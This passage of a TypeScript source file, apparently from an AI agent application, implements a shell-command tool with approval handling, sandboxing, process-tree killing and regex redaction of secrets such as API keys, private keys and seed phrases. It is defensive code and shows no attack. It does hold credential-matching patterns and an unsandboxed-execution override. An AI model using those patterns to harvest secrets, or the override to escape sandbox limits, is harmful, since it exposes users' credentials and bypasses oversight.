import { connectorPauseStore } from "../../mcp/connector-pause";
import { isAnthropicSubscriptionToken } from "../../../shared/anthropic-subscription-token";
import {
  assertExternalActionCurrent,
  auditShellEnvironment,
  dispatchExternal,
  retainBackgroundAction,
} from "../runtime/external-action";
import { enforceResponsibilityToolPolicy } from "../../automation/responsibility-task-policy";
import { trailingBackgroundCommand } from "./trailing-background-command";
import { spawn, ChildProcess, execSync } from "child_process";
import * as path from "path";
import * as os from "os";
import { existsSync } from "fs";
import * as fsp from "fs/promises";
import type { Workspace, CommandTerminationReason } from "../../../shared/types";
import type { AgentDaemon } from "../daemon";
import { GuardrailManager, containsShellControlOperator } from "../../guardrails/guardrail-manager";
import { BuiltinToolsSettingsManager, type RunCommandApprovalMode } from "./builtin-settings";
import { extractArtifactPathCandidates } from "../step-contract";
import { ShellSessionManager, isLikelyInteractiveCommand } from "./shell-session-manager";
import { createSandbox, type ISandbox } from "../sandbox/sandbox-factory";
import {
  getLoopbackListenerGuard,
  type LoopbackListenerViolation,
} from "../sandbox/loopback-listener-guard";
import { getBackgroundProcessManager, type BackgroundProcessLaunch } from "./background-processes";
import { startOutputRelay } from "./output-relay";
import { unrunTestsHint } from "./unrun-tests-hint";
import { terminalTabMarkdownLink } from "../../../shared/terminal-tab-links";
import { applyNonInteractiveEnvDefaults } from "../sandbox/non-interactive-env";
import { releaseHeldOutput } from "../sandbox/release-held-output";
import { OUTPUT_TRUNCATED_MARKER, boundOutput } from "../sandbox/bounded-output";
import { loadPolicies, type AdminPolicies } from "../../admin/policies";
import { canEnableSubprocessNetwork } from "../../security/subprocess-network-policy";
import { authorizationFingerprint } from "../../security/authorization-identity";
import {
  RUN_COMMAND_DEFAULT_TIMEOUT_MS,
  RUN_COMMAND_MAX_TIMEOUT_MS,
} from "../run-command-timeouts";
import { createLogger } from "../../utils/logger";
import { relativePathEscapes } from "../../utils/path-containment";
import {
  describeFormulaCacheRestore,
  restoreXlsxFormulaCaches,
} from "../../utils/document-generators/spreadsheet-formula-cache";
import {
  findChangedWorkbooks,
  snapshotWorkbooks,
  type WorkbookSnapshot,
} from "../../utils/document-generators/spreadsheet-workbook-changes";

import {
  isLikelyNetworkShellCommand,
  maskShellDataArguments,
  runsAutoApprovalBarredCommand,
  runsSensitiveShellCommand,
} from "../../../shared/shell-network";
import {
  authorizeToolActionWithFallback,
  evaluateWorkspaceFilesystemAccess,
  hasEffectiveFilesystemScope,
} from "../../security/access-profile-paths";
import { redactResolvedSecrets } from "../../security/secret-references/known-secret-values";

/**
 * Executables whose arguments are code, not data. Approval reuse must never
 * normalize their arguments — see getCommandSignature.
 */
const INTERPRETER_EXECUTABLES = new Set([
  "sh",
  "bash",
  "zsh",
  "dash",
  "ksh",
  "fish",
  "csh",
  "tcsh",
  "cmd",
  "cmd.exe",
  "powershell",
  "powershell.exe",
  "pwsh",
  "node",
  "deno",
  "bun",
  "python",
  "python2",
  "python3",
  "perl",
  "ruby",
  "php",
  "osascript",
  "env",
  "eval",
  "xargs",
  "nohup",
  "sudo",
  "doas",
]);

const log = createLogger("ShellTools");

type RunCommandResult = {
  success: boolean;
  stdout: string;
  stderr: string;
  exitCode: number | null;
  truncated?: boolean;
  terminationReason?: CommandTerminationReason;
  hint?: string;
  /** The limit the command hit. Unset when an aborted call stopped it instead. */
  timedOutAfterMs?: number;
  /** Formula results restored in workbooks the command saved without them (see runCommand). */
  workbookNotes?: string[];
};

/** Workbooks restored after one command; more are left as the command saved them. */
const MAX_RESTORED_WORKBOOKS = 10;
/** Files named in one command whose changes are counted. */
const MAX_TRACKED_FILES = 50;

/**
 * Strip ANSI/VT control sequences and normalize line endings produced by the
 * `script` PTY wrapper used for CLI agent commands (e.g. codex, claude).
 * `script` converts LF→CRLF and may inject escape sequences; both would render
 * as garbled characters in the CommandOutput terminal UI if not cleaned.
 */
function stripScriptControlCodes(text: string): string {
  return text
    // VT/CSI escape sequences (covers colour, cursor movement, etc.)
    .replace(/\x1b\[[0-9;]*[a-zA-Z]/g, "")
    // Other ESC-prefixed sequences (OSC, DCS, etc.)
    .replace(/\x1b[@-_][0-?]*[ -/]*[@-~]/g, "")
    // Bare ESC characters left over
    .replace(/\x1b/g, "")
    // CRLF → LF, then lone CR → LF
    .replace(/\r\n/g, "\n")
    .replace(/\r/g, "\n")
    // Strip the `script` session header/trailer lines
    .replace(/^Script started on .*\n?/m, "")
    .replace(/^Script done on .*\n?/m, "");
}

// Limits to prevent runaway commands
const MAX_TIMEOUT = RUN_COMMAND_MAX_TIMEOUT_MS;
const DEFAULT_TIMEOUT = RUN_COMMAND_DEFAULT_TIMEOUT_MS; // as the run_command schema documents
// Kill commands this long before the executor's own tool deadline so a timed-out
// command still returns its partial output instead of a bare tool timeout.
const EXECUTOR_DEADLINE_GRACE_MS = 3_000;
const MAX_OUTPUT_SIZE = 100 * 1024; // 100KB max output
const UNSANDBOXED_SHELL_OVERRIDE_ENV = "COWORK_ALLOW_UNSANDBOXED_SHELL";

const SHELL_OUTPUT_REDACTION_PATTERNS: Array<{ pattern: RegExp; replacement: string }> = [
  {
    // Solana and similar wallets often print a recovery phrase in this exact format.
    pattern:
      /(Save this seed phrase to recover your new keypair:\s*\n)([a-z]+(?:\s+[a-z]+){11,23})(\s*\n?)/gi,
    replacement: "$1[REDACTED_SEED_PHRASE]$3",
  },
  {
    // Generic "seed phrase:" / "mnemonic:" style output.
    pattern:
      /((?:seed phrase|recovery phrase|mnemonic)[^:\n]{0,40}:\s*\n?)([a-z]+(?:\s+[a-z]+){11,23})(\s*\n?)/gi,
    replacement: "$1[REDACTED_SEED_PHRASE]$3",
  },
  {
    pattern:
      /-----BEGIN(?: [A-Z]+)? PRIVATE KEY-----[\s\S]*?-----END(?: [A-Z]+)? PRIVATE KEY-----/g,
    replacement: "[REDACTED_PRIVATE_KEY]",
  },
  // OpenAI-style API keys
  { pattern: /\bsk-[A-Za-z0-9_-]{16,}\b/g, replacement: "[REDACTED_API_KEY]" },
  // Anthropic API keys
  { pattern: /\bsk-ant-[A-Za-z0-9_-]{16,}\b/g, replacement: "[REDACTED_API_KEY]" },
  // AWS access key IDs
  { pattern: /\bAKIA[0-9A-Z]{16}\b/g, replacement: "[REDACTED_AWS_KEY]" },
  // GitHub tokens
  { pattern: /\bgh[pousr]_[A-Za-z0-9_]{16,}\b/g, replacement: "[REDACTED_GITHUB_TOKEN]" },
  // Bearer tokens in output
  { pattern: /\bBearer\s+[A-Za-z0-9._~+/=-]{20,}\b/gi, replacement: "Bearer [REDACTED]" },
  // JWT tokens (header.payload.signature)
  {
    pattern: /\beyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\b/g,
    replacement: "[REDACTED_JWT]",
  },
  // JSON fields containing tokens/secrets/keys with string values
  {
    pattern:
      /("(?:access_token|refresh_token|api_key|apiKey|secret_key|client_secret|password|token)":\s*")([^"]{8,})(")/gi,
    replacement: "$1[REDACTED]$3",
  },
];

// JSON byte-array secret keys (e.g., a Solana id.json keypair). Only arrays of
// 32+ byte values (0-255) qualify, and only when key-sized (32 or 64 bytes) or
// printed under a secret/private/seed label, so ordinary number lists such as
// `print(df.age.tolist())` stay readable.
const SECRET_KEY_ARRAY_CANDIDATE = /\[(?:\s*\d{1,3}\s*,){31,}\s*\d{1,3}\s*\]/g;
const SECRET_KEY_BYTE_LENGTHS = new Set([32, 64]);
const SECRET_KEY_LABEL = /secret|private|seed|key ?pair|mnemonic|signing/i;
const SECRET_KEY_LABEL_WINDOW = 80;

function redactSecretKeyArrays(output: string): string {
  return output.replace(SECRET_KEY_ARRAY_CANDIDATE, (match: string, offset: number) => {
    const values = match
      .slice(1, -1)
      .split(",")
      .map((value) => Number(value.trim()));
    if (values.some((value) => !Number.isInteger(value) || value > 255)) return match;
    const label = output.slice(Math.max(0, offset - SECRET_KEY_LABEL_WINDOW), offset);
    return SECRET_KEY_BYTE_LENGTHS.has(values.length) || SECRET_KEY_LABEL.test(label)
      ? "[REDACTED_SECRET_KEY_ARRAY]"
      : match;
  });
}

/**
 * Redact secrets from command output before it reaches task logs or model context: the
 * patterns run_command output goes through. read_terminal applies them to the user's tabs.
 */
export function redactShellOutput(output: string): string {
  if (!output) return "";
  let sanitized = redactResolvedSecrets(output);
  for (const { pattern, replacement } of SHELL_OUTPUT_REDACTION_PATTERNS) {
    sanitized = sanitized.replace(pattern, replacement);
  }
  return redactSecretKeyArrays(sanitized);
}

/**
 * Validate that a PID is a safe positive integer
 * Prevents command injection if PID is somehow not a number
 */
function isValidPid(pid: unknown): pid is number {
  return typeof pid === "number" && Number.isInteger(pid) && pid > 0 && pid <= 4194304; // Max PID on Linux (can be configured higher, but this is safe default)
}

/**
 * Check if a process with the given PID exists and is owned by the current user
 * Returns false if the process doesn't exist or is owned by another user
 */
function isProcessOwnedByCurrentUser(pid: number): boolean {
  if (!isValidPid(pid)) return false;

  try {
    // Use kill with signal 0 to check if process exists and we have permission to signal it
    // This will throw EPERM if process exists but is owned by another user
    // This will throw ESRCH if process doesn't exist
    process.kill(pid, 0);
    return true;
  } catch (error) {
    // ESRCH = no such process (that's fine, process exited)
    // EPERM = permission denied (process exists but owned by another user - DON'T KILL)
    if ((error as NodeJS.ErrnoException).code === "EPERM") {
      log.warn(`Process ${pid} exists but is owned by another user, skipping`);
      return false;
    }
    // Process doesn't exist, that's fine
    return false;
  }
}

/**
 * Validate username for safe use in shell commands
 * Prevents command injection via USER environment variable
 */
function isValidUsername(username: string | undefined): username is string {
  if (!username) return false;
  // Username must be alphanumeric, underscore, or dash (standard POSIX username chars)
  // Max length 32 chars (common limit)
  return /^[a-zA-Z0-9_-]{1,32}$/.test(username);
}

function getLeadingShellTokens(command: string, maxTokens = 16): string[] {
  const tokens: string[] = [];
  const pattern = /\s*(?:"([^"]*)"|'([^']*)'|(\S+))/g;
  let match: RegExpExecArray | null;
  while ((match = pattern.exec(command)) !== null && tokens.length < maxTokens) {
    const token = match[1] ?? match[2] ?? match[3] ?? "";
    if (!token) continue;
    tokens.push(token);
  }
  return tokens;
}

function shouldUsePersistentShell(command: string): boolean {
  const text = String(command || "");
  return (
    process.platform !== "win32" &&
    !isLikelyInteractiveCommand(text) &&
    !/^(?:\s*)(?:script|apply_patch)\b/i.test(text) &&
    !/[\r\n]/.test(text) &&
    // Exclude commands containing shell operators. Note: this is a best-effort
    // textual scan — operators inside quoted strings (e.g. "foo | bar") will
    // also trigger this exclusion. That is intentional: we err on the side of
    // the safe, stateless subprocess path when operator chars appear anywhere.
    !/(?:&&|\|\||[|;])/.test(text)
  );
}

const UNSANDBOXED_APPROVAL_TEXT =
  "This computer has no OS sandbox for shell commands, so this command would run with your full user permissions, outside the workspace limits. Approve only if you trust it.";

function shouldSandboxShellCommand(input: {
  persistentShellAllowed: boolean;
  requireSandboxForShell: boolean;
  accessSandboxMode?: string;
  accessApprovalPolicy?: string;
  hasScopedAccessRules?: boolean;
}): boolean {
  const fullAccessProfile =
    input.accessSandboxMode === "danger-full-access" &&
    input.accessApprovalPolicy === "never" &&
    input.hasScopedAccessRules !== true;
  return (
    (!input.persistentShellAllowed && !fullAccessProfile) ||
    input.requireSandboxForShell ||
    !fullAccessProfile
  );
}

function isSandboxRuntimeFailure(stderr: string, exitCode: number | null): boolean {
  if (exitCode === 134) return true;
  const text = stderr || "";
  if (/sandbox_apply/i.test(text)) return true;
  if (/Abort trap(?::\s*\d+)?/i.test(text) && /sandbox-exec/i.test(text)) return true;
  if (
    /sandbox-exec/i.test(text) &&
    /(?:failed|aborted|killed|Operation not permitted)/i.test(text)
  ) {
    return true;
  }
  return false;
}

function buildEmptyCommandFailureMessage(input: {
  exitCode: number | null;
  cwd: string;
  workspacePath: string;
  sandboxType: string;
}): string {
  const exitCode = input.exitCode === null ? "unknown" : String(input.exitCode);
  return (
    `Command exited with no output (exit ${exitCode}). ` +
    `This can be normal for shell predicates such as test, false, or grep -q. ` +
    `sandbox=${input.sandboxType}; cwd=${input.cwd}; workspace=${input.workspacePath}`
  );
}

function getExecutableTokenIndex(tokens: string[]): number {
  const isEnvAssignment = (token: string): boolean =>
    /^[A-Za-z_][A-Za-z0-9_]*=(?:"[^"]*"|'[^']*'|\S*)$/.test(token);

  let index = 0;
  while (index < tokens.length && isEnvAssignment(tokens[index])) {
    index += 1;
  }

  if (tokens[index] === "env") {
    index += 1;
    while (
      index < tokens.length &&
      (tokens[index].startsWith("-") || isEnvAssignment(tokens[index]))
    ) {
      index += 1;
    }
  }
  return index;
}

function isApplyPatchToken(token: string): boolean {
  const executableName = token.split(/[\\/]/).pop()?.toLowerCase() || "";
  return executableName === "apply_patch";
}

function tryExtractNestedShellCommand(executableName: string, args: string[]): string | null {
  if (args.length === 0) return null;

  const lowerExecutable = executableName.toLowerCase();
  const isUnixShell =
    lowerExecutable === "sh" ||
    lowerExecutable === "bash" ||
    lowerExecutable === "zsh" ||
    lowerExecutable === "dash" ||
    lowerExecutable === "ash" ||
    lowerExecutable === "ksh" ||
    lowerExecutable === "fish";
  const isPowerShell = lowerExecutable === "powershell" || lowerExecutable === "pwsh";
  const isCmd = lowerExecutable === "cmd" || lowerExecutable === "cmd.exe";

  if (isUnixShell) {
    for (let i = 0; i < args.length - 1; i += 1) {
      const arg = args[i];
      if (arg === "-c" || arg === "-lc" || arg === "-cl" || arg === "-ic" || arg === "-ci") {
        return args[i + 1] || null;
      }
    }
    return null;
  }

  if (isPowerShell) {
    for (let i = 0; i < args.length - 1; i += 1) {
      const arg = args[i].toLowerCase();
      if (arg === "-command" || arg === "-c") {
        return args[i + 1] || null;
      }
    }
    return null;
  }

  if (isCmd) {
    for (let i = 0; i < args.length - 1; i += 1) {
      const arg = args[i].toLowerCase();
      if (arg === "/c" || arg === "/k") {
        return args[i + 1] || null;
      }
    }
    return null;
  }

  return null;
}

function containsApplyPatchCommandBoundary(command: string): boolean {
  const normalized = String(command || "").trim();
  if (!normalized) return false;
  return /(?:^|&&\s*|\|\|\s*|[;|]\s*)apply_patch(?:\s|$)/i.test(normalized);
}

function isDirectApplyPatchInvocation(command: string, depth = 0): boolean {
  if (depth > 3) return false;
  const tokens = getLeadingShellTokens(command, 64);
  if (tokens.length === 0) return false;

  const executableIndex = getExecutableTokenIndex(tokens);
  const executable = tokens[executableIndex] || "";
  if (!executable) return false;
  if (isApplyPatchToken(executable)) return true;

  const executableName = executable.split(/[\\/]/).pop()?.toLowerCase() || "";
  const nestedCommand = tryExtractNestedShellCommand(
    executableName,
    tokens.slice(executableIndex + 1),
  );
  if (!nestedCommand) return false;
  if (containsApplyPatchCommandBoundary(nestedCommand)) return true;
  return isDirectApplyPatchInvocation(nestedCommand, depth + 1);
}

function resolveShellForCommandExecution(): string {
  if (process.platform === "win32") {
    // Prefer PowerShell 7+ (pwsh), then Windows PowerShell, then cmd.exe
    const pwshPath = "C:\\Program Files\\PowerShell\\7\\pwsh.exe";
    if (existsSync(pwshPath)) return pwshPath;
    const systemRoot = process.env.SystemRoot || "C:\\Windows";
    const powershellPath = path.join(
      systemRoot,
      "System32",
      "WindowsPowerShell",
      "v1.0",
      "powershell.exe",
    );
    if (existsSync(powershellPath)) return powershellPath;
    return process.env.COMSPEC || "cmd.exe";
  }

  const envShell = process.env.SHELL;
  if (envShell && existsSync(envShell)) return envShell;

  // In minimal Linux containers (e.g., Alpine), /bin/bash may not exist.
  if (existsSync("/bin/bash")) return "/bin/bash";
  if (existsSync("/bin/sh")) return "/bin/sh";

  // Last resort: fall back to whatever is set (even if it doesn't exist).
  return envShell || "/bin/sh";
}

function buildSafeShellPath(platform: NodeJS.Platform, envPath: string | undefined): string {
  if (platform === "win32") return envPath || "";

  const basePaths = [
    ...(platform === "darwin" ? ["/opt/homebrew/bin", "/opt/homebrew/sbin"] : []),
    "/usr/local/bin",
    "/usr/bin",
    "/bin",
    "/usr/sbin",
    "/sbin",
  ];
  const inheritedPaths = String(envPath || "")
    .split(path.delimiter)
    .map((entry) => entry.trim())
    .filter(Boolean);
  return Array.from(new Set([...basePaths, ...inheritedPaths])).join(path.delimiter);
}

function positiveFiniteNumber(value: unknown): number | undefined {
  return typeof value === "number" && Number.isFinite(value) && value > 0 ? value : undefined;
}

/**
 * Kill timeout for a run_command call: an explicit input timeout (timeout,
 * timeout_ms, timeout_seconds) wins, up to the executor's budget for the call
 * (runtime.timeoutMs); otherwise that budget minus a grace period; otherwise
 * the default. The executor clamps explicit requests to the step budget, so the
 * kill timer must not outlive it. Never above RUN_COMMAND_MAX_TIMEOUT_MS.
 */
export function resolveRunCommandTimeoutMs(input: unknown, runtimeTimeoutMs?: unknown): number {
  const source = input && typeof input === "object" ? (input as Record<string, unknown>) : {};
  const timeoutSeconds = positiveFiniteNumber(source.timeout_seconds);
  const explicitMs =
    positiveFiniteNumber(source.timeout) ??
    positiveFiniteNumber(source.timeout_ms) ??
    (timeoutSeconds === undefined ? undefined : timeoutSeconds * 1000);
  const budgetMs = positiveFiniteNumber(runtimeTimeoutMs);
  const resolvedMs =
    explicitMs !== undefined
      ? Math.min(explicitMs, budgetMs ?? explicitMs)
      : budgetMs === undefined
        ? DEFAULT_TIMEOUT
        : Math.max(budgetMs - EXECUTOR_DEADLINE_GRACE_MS, Math.ceil(budgetMs / 2));
  return Math.min(Math.round(resolvedMs), MAX_TIMEOUT);
}

// Commands that normally run until stopped: dev servers, file servers, watchers.
const LONG_RUNNING_COMMAND_PATTERN = new RegExp(
  [
    String.raw`\b(?:npm|pnpm|yarn|bun)\s+(?:run\s+)?(?:dev|start|serve|watch|preview)\b`,
    String.raw`\bvite\b(?!\s+build)`,
    String.raw`\b(?:next|nuxt|astro|remix)\s+(?:dev|start)\b`,
    String.raw`\b(?:ng|webpack)\s+serve\b|\bwebpack-dev-server\b`,
    String.raw`\breact-scripts\s+start\b|\bgatsby\s+develop\b`,
    String.raw`\b(?:nodemon|http-server|live-server|serve|uvicorn|gunicorn)\b`,
    String.raw`\bhttp\.server\b|\bSimpleHTTPServer\b|\bflask\s+run\b|\brunserver\b`,
    String.raw`\b(?:rails\s+s(?:erver)?|jekyll\s+serve|hugo\s+server)\b`,
    String.raw`(?:^|\s)--watch\b|\btail\s+-f\b`,
  ].join("|"),
  "i",
);

export const LONG_RUNNING_COMMAND_HINT =
  "This looks like a server or watcher that runs until it is stopped. Run it with " +
  "run_command background: true, read its output with process_output, and stop it with " +
  "stop_process when you are done.";

export function looksLikeLongRunningCommand(command: string): boolean {
  return LONG_RUNNING_COMMAND_PATTERN.test(String(command || ""));
}

/**
 * Tells the agent which limit stopped its command and how to give it more time.
 * A bare "timed out" reads as "the work is too big", and it shrinks the work instead.
 */
function withTimeoutHint(command: string, result: RunCommandResult): RunCommandResult {
  if (result.terminationReason !== "timeout" || result.hint) return result;
  const limitMs = result.timedOutAfterMs;
  const limit = limitMs === undefined ? "" : `It hit its ${limitMs / 1000}s limit. `;
  if (looksLikeLongRunningCommand(command)) {
    return { ...result, hint: `${limit}${LONG_RUNNING_COMMAND_HINT}` };
  }
  if (limitMs === undefined) return result;
  const longerTimeout =
    limitMs < MAX_TIMEOUT
      ? `set timeout higher (up to ${MAX_TIMEOUT} ms, ${MAX_TIMEOUT / 60_000} minutes, but just ` +
        "under 15 minutes outside deep work), or "
      : "";
  return {
    ...result,
    hint:
      `${limit}This does not mean the work is too big. If the command needs more time, ` +
      `${longerTimeout}start it with background: true, which has no such limit, and follow it ` +
      "with process_output.",
  };
}

export const SHELL_APPLESCRIPT_HINT =
  "osascript run from the shell cannot reach other apps here (its scripting connection is " +
  "blocked), so app terms fail to resolve. Use the run_applescript tool for the same script; " +
  "find it with tool_search if it is not loaded.";

/** A failed shell osascript means app automation, which run_applescript provides. */
export function withShellAppleScriptHint(
  command: string,
  result: RunCommandResult,
): RunCommandResult {
  if (result.success !== false || result.hint) return result;
  if (!/(?:^|[\s;&|(])osascript\b/.test(command)) return result;
  return { ...result, hint: SHELL_APPLESCRIPT_HINT };
}

function describeLoopbackViolation(violation: LoopbackListenerViolation): string {
  return (
    `Stopped: the command listened on ${violation.address} (pid ${violation.pid}), which is ` +
    "reachable from the network, while shell network access is off. TCP listeners require " +
    "network access enabled by the task profile and administrator policy."
  );
}

/**
 * Signal a command's whole tree: its descendants and, when it leads
 * its own process group, every remaining member of that group.
 */
function signalProcessTree(pid: number | undefined, signal: NodeJS.Signals, group: boolean): void {
  if (!isValidPid(pid)) return;
  killProcessTree(pid, signal);
  if (!group || process.platform === "win32") return;
  try {
    process.kill(-pid, signal);
  } catch {
    // The group is already empty.
  }
}

/**
 * Get the shell arguments for running a command string.
 * Unix shells use -c, PowerShell uses -Command, cmd.exe uses /c.
 */
function getShellArgs(shell: string, command: string): string[] {
  if (process.platform === "win32") {
    const lowerShell = shell.toLowerCase();
    if (lowerShell.includes("powershell") || lowerShell.includes("pwsh")) {
      return ["-NoProfile", "-Command", command];
    }
    // cmd.exe
    return ["/c", command];
  }
  return ["-c", command];
}

function resolveCommandCwd(workspacePath: string, cwd?: string): string {
  if (!cwd || cwd === ".") return workspacePath;
  const expanded =
    cwd === "~"
      ? os.homedir()
      : cwd.startsWith("~/") || cwd.startsWith("~\\")
        ? path.join(os.homedir(), cwd.slice(2))
        : cwd;
  if (path.isAbsolute(expanded) || /^[A-Za-z]:[\\/]/.test(expanded)) return expanded;
  return path.resolve(workspacePath, expanded);
}

function resolveDockerSandboxCwd(workspacePath: string, cwd: string): string {
  const relative = path.relative(path.resolve(workspacePath), path.resolve(cwd));
  if (relative === "") return "/workspace";
  if (relativePathEscapes(relative)) return cwd;
  return path.posix.join("/workspace", relative.split(path.sep).join("/"));
}

/**
 * Get all descendant process IDs for a given parent PID.
 * Uses pgrep on Unix, wmic on Windows.
 * Only returns processes owned by the current user for security.
 */
function getDescendantPids(parentPid: number): number[] {
  if (!isValidPid(parentPid)) {
    log.error(`Invalid parent PID: ${parentPid}`);
    return [];
  }

  if (process.platform === "win32") {
    return getDescendantPidsWindows(parentPid);
  }

  const currentUser = process.env.USER;
  // Validate username to prevent command injection
  const safeUser = isValidUsername(currentUser) ? currentUser : undefined;
  if (currentUser && !safeUser) {
    log.warn("Invalid USER env var, aborting descendant PID lookup");
    return [];
  }

  const descendants: number[] = [];
  const toProcess: number[] = [parentPid];
  const seen = new Set<number>(); // Prevent infinite loops from circular references

  while (toProcess.length > 0) {
    const pid = toProcess.pop()!;
    if (seen.has(pid)) continue;
    seen.add(pid);

    try {
      // pgrep -P finds direct children of the given PID
      // Add -U $USER to only find processes owned by current user (security)
      const pgrepCmd = safeUser ? `pgrep -P ${pid} -U ${safeUser}` : `pgrep -P ${pid}`;

      const output = execSync(pgrepCmd, {
        encoding: "utf-8",
        timeout: 1000,
        // Don't inherit env to avoid any injection via environment
        env: { PATH: "/usr/bin:/bin" },
      });

      const childPids = output
        .trim()
        .split("\n")
        .filter((line) => line.length > 0)
        .map((line) => parseInt(line, 10))
        .filter((childPid) => isValidPid(childPid) && !seen.has(childPid));

      descendants.push(...childPids);
      toProcess.push(...childPids);
    } catch {
      // pgrep returns non-zero if no children found, which is fine
    }
  }

  return descendants;
}

/**
 * Windows-specific: get descendant PIDs using wmic.
 */
function getDescendantPidsWindows(parentPid: number): number[] {
  const descendants: number[] = [];
  const toProcess: number[] = [parentPid];
  const seen = new Set<number>();

  while (toProcess.length > 0) {
    const pid = toProcess.pop()!;
    if (seen.has(pid)) continue;
    seen.add(pid);

    try {
      // Use PowerShell Get-CimInstance (works on Windows 10+/11) with wmic as fallback
      let output: string;
      try {
        output = execSync(
          `powershell.exe -NoProfile -Command "Get-CimInstance Win32_Process -Filter 'ParentProcessId=${pid}' | Select-Object -ExpandProperty ProcessId"`,
          { encoding: "utf-8", timeout: 5000 },
        );
      } catch {
        // Fallback to wmic for older Windows versions
        output = execSync(`wmic process where (ParentProcessId=${pid}) get ProcessId /format:csv`, {
          encoding: "utf-8",
          timeout: 3000,
        });
      }
      const childPids = output
        .split("\n")
        .map((line) => {
          const trimmed = line.trim();
          // Handle both PowerShell output (plain numbers) and wmic CSV (Node,PID)
          if (trimmed.includes(",")) {
            const parts = trimmed.split(",");
            return parts[parts.length - 1];
          }
          return trimmed;
        })
        .filter(Boolean)
        .map((s) => parseInt(s!, 10))
        .filter((p) => isValidPid(p) && !seen.has(p));

      descendants.push(...childPids);
      toProcess.push(...childPids);
    } catch {
      // No children found or process enumeration failed
    }
  }

  return descendants;
}

/**
 * Kill a process and all its descendants
 * Enumerates the tree first, then signals the parent before its descendants
 * Only kills processes owned by the current user for security
 */
function killProcessTree(pid: number, signal: NodeJS.Signals): void {
  if (!isValidPid(pid)) {
    log.error(`Refusing to kill invalid PID: ${pid}`);
    return;
  }

  // On Windows, use taskkill for tree kill (POSIX signals don't apply)
  if (process.platform === "win32") {
    try {
      execSync(`taskkill /PID ${pid} /T /F`, { timeout: 5000 });
    } catch {
      // Process may have already exited
    }
    return;
  }

  // Enumerate while the parent is alive; its children are reparented once it dies.
  const descendants = getDescendantPids(pid);

  // Signal the parent first: a shell whose running child dies before the shell
  // itself is signalled goes on to the next command of its script.
  if (isProcessOwnedByCurrentUser(pid)) {
    try {
      process.kill(pid, signal);
    } catch {
      // Process may have already exited
    }
  }

  // Then the descendants, deepest children first
  for (const descendantPid of descendants.reverse()) {
    // Double-check ownership before killing each process
    if (isProcessOwnedByCurrentUser(descendantPid)) {
      try {
        process.kill(descendantPid, signal);
      } catch {
        // Process may have already exited
      }
    }
  }
}

/**
 * ShellTools implements shell command execution with user approval
 */
export class ShellTools {
  private static readonly verificationCommandTtlMs = 120_000;
  private static runningVerificationCommands = new Map<string, { startedAt: number }>();
  private static recentVerificationResults = new Map<
    string,
    { completedAt: number; result: RunCommandResult }
  >();
  private readonly recentApprovals = new Map<string, { approvedAt: number; count: number }>();
  private readonly approvalWindowMs = 2 * 60 * 1000;
  private readonly bundleApprovalWindowMs = 10 * 60 * 1000;
  private bundleApproval: { approvedAt: number; count: number } | null = null;
  // Track the currently running child process for stdin support
  private activeProcess: ChildProcess | null = null;
  private activeRemoteController: AbortController | null = null;
  // Set only for a direct child launched as leader of its own POSIX group.
  private activeProcessGroupPid: number | null = null;
  // Track escalation timeouts so we can cancel them when process exits
  private escalationTimeouts: ReturnType<typeof setTimeout>[] = [];
  // Prevent multiple concurrent kill attempts
  private killInProgress = false;
  // Unique identifier for the current process session (prevents PID reuse issues)
  private processSessionId = 0;
  // Track user-initiated kills to signal termination reason to agent
  private userKillRequested = false;

  constructor(
    private workspace: Workspace,
    private daemon: AgentDaemon,
    private taskId: string,
  ) {}

  /**
   * Update the workspace for this tool
   */
  setWorkspace(workspace: Workspace): void {
    const previousScope = this.getShellAccessScopeFingerprint(this.workspace);
    const previousWorkspaceId = this.workspace.id;
    this.workspace = workspace;
    const nextScope = this.getShellAccessScopeFingerprint(workspace);
    if (previousScope !== nextScope) {
      this.activeRemoteController?.abort();
      // Approval reuse is scoped to the effective policy.  A profile/root
      // change must not let a command approved under the old scope run under
      // the new one. Persistent shells carry cwd/env state, so close the old
      // runtime as well when the session manager exposes that operation.
      this.recentApprovals.clear();
      this.bundleApproval = null;
      const shellSessions = ShellSessionManager.getInstance() as Any;
      if (typeof shellSessions.closeSession === "function") {
        void shellSessions.closeSession(this.taskId, previousWorkspaceId);
      }
    }
  }

  private getShellAccessScopeFingerprint(workspace: Workspace): string {
    return authorizationFingerprint({
      workspaceId: workspace.id,
      workspacePath: workspace.path,
      permissions: workspace.permissions,
    });
  }

  private getVerificationCommandKey(command: string, cwd: string): string | null {
    const normalized = command.replace(/\s+/g, " ").trim();
    if (
      !/^(?:npx\s+)?tsc\b.*\s--noEmit\b/.test(normalized) &&
      !/^npm\s+run\s+(?:type-check|build:react|build:electron|build:daemon|build:connectors)\b/.test(
        normalized,
      )
    ) {
      return null;
    }
    return `${cwd}::${normalized}`;
  }

  private async waitForVerificationCommandResult(key: string): Promise<RunCommandResult | null> {
    const now = Date.now();
    // Completed checks are evidence for their source snapshot, not future runs.
    // Retain sharing only for callers that joined the same in-flight command.
    const running = ShellTools.runningVerificationCommands.get(key);
    if (!running || now - running.startedAt > ShellTools.verificationCommandTtlMs) {
      ShellTools.runningVerificationCommands.delete(key);
      return null;
    }

    this.daemon.logEvent(this.taskId, "log", {
      message: "Reusing concurrent workspace verification command result",
    });

    while (Date.now() - running.startedAt <= ShellTools.verificationCommandTtlMs) {
      await new Promise((resolve) => setTimeout(resolve, 500));
      const completed = ShellTools.recentVerificationResults.get(key);
      if (completed && completed.completedAt >= running.startedAt) {
        return { ...completed.result };
      }
      if (!ShellTools.runningVerificationCommands.has(key)) break;
    }
    return null;
  }

  private markVerificationCommandRunning(key: string): void {
    ShellTools.runningVerificationCommands.set(key, { startedAt: Date.now() });
  }

  private pruneVerificationCommandCache(now = Date.now()): void {
    for (const [key, entry] of ShellTools.recentVerificationResults.entries()) {
      if (now - entry.completedAt > ShellTools.verificationCommandTtlMs) {
        ShellTools.recentVerificationResults.delete(key);
      }
    }
    for (const [key, entry] of ShellTools.runningVerificationCommands.entries()) {
      if (now - entry.startedAt > ShellTools.verificationCommandTtlMs) {
        ShellTools.runningVerificationCommands.delete(key);
      }
    }
  }

  private recordVerificationCommandResult(
    key: string | null,
    result: RunCommandResult,
  ): RunCommandResult {
    if (!key) return result;
    this.pruneVerificationCommandCache();
    ShellTools.runningVerificationCommands.delete(key);
    ShellTools.recentVerificationResults.set(key, {
      completedAt: Date.now(),
      result: { ...result },
    });
    return result;
  }

  private allowUnsandboxedShellFallback(policies: AdminPolicies): boolean {
    return (
      (this.workspace.permissions.accessSandboxMode === undefined ||
        this.workspace.permissions.accessSandboxMode === "danger-full-access") &&
